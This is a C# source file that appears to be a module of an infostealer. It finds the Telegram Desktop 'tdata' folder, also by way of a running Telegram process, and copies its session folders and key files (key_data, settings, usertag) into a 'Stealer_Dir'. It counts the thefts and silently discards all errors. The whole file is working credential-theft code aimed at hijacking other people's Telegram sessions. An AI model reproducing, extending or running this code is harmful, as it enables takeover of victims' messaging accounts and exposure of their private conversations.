using System;
using System.Diagnostics;
using System.IO;
using System.Threading.Tasks;


//TELEGRAM DEFAULT GETING


namespace SHARP
{
    class Telegram
{
        private static string GetTdata()
{
            string TelegramDesktopPath = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData) + "\\Telegram Desktop\\tdata";
            Process[] TelegramProcesses = Process.GetProcessesByName("Telegram");

            if (TelegramProcesses.Length == 0)
                return TelegramDesktopPath;
            else
                return Path.Combine(
                    Path.GetDirectoryName(
                        ProcessList.ProcessExecutablePath(
                            TelegramProcesses[0])), "tdata");
}

        public static async Task GetTelegramSessions(string head)
{
            string Stealer_Dir = head;
            string TelegramDesktopPath = GetTdata();
            try
{
                if (!Directory.Exists(TelegramDesktopPath))
                    return;
                Stealer_Dir = Stealer_Dir + "\\Telegram";
                Directory.CreateDirectory(Stealer_Dir);

                string[] Directories = Directory.GetDirectories(TelegramDesktopPath);
                string[] Files = Directory.GetFiles(TelegramDesktopPath);

                foreach (string dir in Directories)
{
                    string name = new DirectoryInfo(dir).Name;
                    if (name.Length == 16)
{
                        string copyTo = Path.Combine(Stealer_Dir, name);
                        Filemanager.CopyDirectory(dir, copyTo);
}
}

                foreach (string file in Files)
{
                    FileInfo finfo = new FileInfo(file);
                    string name = finfo.Name;
                    string copyTo = Path.Combine(Stealer_Dir, name);
                    if (finfo.Length > 5120)
                        continue;
                    if (name.EndsWith("s") && name.Length == 17)
{
                        finfo.CopyTo(copyTo);
                        continue;
}
                    if (name.StartsWith("usertag") || name.StartsWith("settings") || name.StartsWith("key_data"))
                        finfo.CopyTo(copyTo);
                    Counting.Telegram++;
}
}
//catch _____LLC_____
catch 
{}}}}
